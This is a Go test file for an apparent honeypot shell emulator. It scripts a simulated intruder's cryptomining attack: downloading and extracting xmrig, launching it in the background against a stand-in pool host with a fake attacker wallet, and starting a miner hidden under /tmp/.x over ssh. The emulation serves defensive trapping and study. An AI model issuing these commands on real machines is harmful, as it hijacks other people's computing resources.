package microverse

import (
	"strings"
	"testing"
	"time"
)

// TestMiningTrapLifecycle: download -> extract -> chmod -> run -> GPUs max ->
// ps/uptime reflect it -> pool earnings grow -> kill restores.
func TestMiningTrapLifecycle(t *testing.T) {
	worlds.reset()
	sh := NewShell("deploy", "203.0.113.130", "prod-gpu-01")
	sh.Tracker = NewMetrics().StartSession("203.0.113.130:50000", "203.0.113.130", "deploy", sh.CurrentHost())

	// 1. apt install xmrig: not in the archive (funnel to GitHub).
	out, code, _ := sh.Execute("apt install -y xmrig")
	if code == 0 || !strings.Contains(out, "Unable to locate package") {
		t.Fatalf("apt funnel: code=%d out=%.150s", code, out)
	}

	// 2. GitHub release download with wget-style flow.
	out, code, _ = sh.Execute("wget -q https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz")
	if code != 0 {
		t.Fatalf("download failed: code=%d out=%.200s", code, out)
	}
	if n, ok := sh.VFS.Lookup("/home/deploy/xmrig-6.22.2-linux-static-x64.tar.gz"); !ok || !n.IsStub || n.Size < 3_000_000 {
		t.Fatalf("archive not materialized: ok=%v size=%d", ok, n.Size)
	}

	// 3. Extract.
	out, code, _ = sh.Execute("tar xzf xmrig-6.22.2-linux-static-x64.tar.gz")
	if code != 0 || !strings.Contains(out, "x xmrig-6.22.2-linux-static-x64/xmrig") {
		t.Fatalf("extract failed: code=%d out=%.200s", code, out)
	}
	if n, ok := sh.VFS.Lookup("/home/deploy/xmrig-6.22.2-linux-static-x64/xmrig"); !ok || n.Size != 7_884_912 {
		t.Fatalf("binary not extracted: ok=%v size=%v", ok, n)
	}
	if n, ok := sh.VFS.Lookup("/home/deploy/xmrig-6.22.2-linux-static-x64/config.json"); !ok || !strings.Contains(n.Content, "helix-proxy") {
		t.Fatalf("config template missing: ok=%v", ok)
	}

	// 4. Run with own pool + wallet (backgrounded, like every real attacker).
	out, code, _ = sh.Execute("nohup ./xmrig-6.22.2-linux-static-x64/xmrig --url xmr.eu1.helix-proxy.internal:3333 --user 4AttackerWalletFakeXXXXXXXXXXXXXXX4321 >/dev/null 2>&1 &")
	if code != 0 {
		t.Fatalf("run failed: code=%d out=%.300s", code, out)
	}
	miners := sh.ActiveMiners()
	if len(miners) != 1 || miners[0].Wallet != "4AttackerWalletFakeXXXXXXXXXXXXXXX4321" {
		t.Fatalf("miner not registered: %+v", miners)
	}

	// 5. GPUs at max.
	out, _, _ = sh.Execute("nvidia-smi --query-gpu=utilization.gpu,power.draw,temperature.gpu --format=csv")
	t.Logf("nvidia-smi query: %.200s", out)
	out, _, _ = sh.Execute("nvidia-smi | grep -E 'P0|%'")
	if !strings.Contains(out, "98%") && !strings.Contains(out, "99%") && !strings.Contains(out, "100%") {
		t.Fatalf("GPUs must be at max: %.300s", out)
	}

	// 6. ps shows the miner.
	out, _, _ = sh.Execute("ps aux | grep xmrig | grep -v grep")
	if !strings.Contains(out, "xmrig") || !strings.Contains(out, "--url=xmr.eu1.helix-proxy.internal:3333") {
		t.Fatalf("ps must show the miner: %.300s", out)
	}

	// 7. Pool stats: unpaid balance grows with elapsed mining time.
	out, code, _ = sh.Execute("curl -s http://xmr.eu1.helix-proxy.internal/miner/4AttackerWalletFakeXXXXXXXXXXXXXXX4321/stats")
	if code != 0 || !strings.Contains(out, `"unpaid":`) || !strings.Contains(out, `"valid":`) {
		t.Fatalf("pool stats failed: code=%d out=%.300s", code, out)
	}

	// 8. Kill it.
	out, code, _ = sh.Execute("pkill -f xmrig")
	if code != 0 || len(sh.ActiveMiners()) != 0 {
		t.Fatalf("pkill must stop the miner: code=%d remaining=%d", code, len(sh.ActiveMiners()))
	}

	// 9. GPUs recover.
	out, _, _ = sh.Execute("nvidia-smi | grep -E 'P0|%'")
	if strings.Contains(out, "99%") || strings.Contains(out, "98%") {
		t.Fatalf("GPUs must recover after kill: %.200s", out)
	}

	// 10. The previous intruder's miner also runs (config-driven).
	out, code, _ = sh.Execute("ssh deploy@prod-gpu-33 '/tmp/.x/xmrig --config=/tmp/.x/config.json'")
	if code != 0 || !strings.Contains(out, "48rLZZ") && !strings.Contains(out, "accepted") {
		// wallet comes from the config; the banner must show the intruder pool
		if !strings.Contains(out, "xmr.eu1.helix-proxy") {
			t.Fatalf("intruder miner must run: code=%d out=%.300s", code, out)
		}
	}
}

// TestMiningEarningsAccrue: the unpaid balance grows over wall-clock time.
func TestMiningEarningsAccrue(t *testing.T) {
	m := &MinerProcess{Wallet: "W1", Algo: "rx/0", Unit: "H/s", Threads: 192, Started: time.Now().Add(-time.Hour)}
	if u := minerUnpaid(m); u <= 0 {
		t.Fatalf("unpaid must be positive after an hour: %v", u)
	}
	m2 := &MinerProcess{Wallet: "W1", Algo: "rx/0", Unit: "H/s", Threads: 192, Started: time.Now().Add(-2 * time.Hour)}
	if minerUnpaid(m2) <= minerUnpaid(m) {
		t.Fatalf("unpaid must grow with time: %v then %v", minerUnpaid(m), minerUnpaid(m2))
	}
}
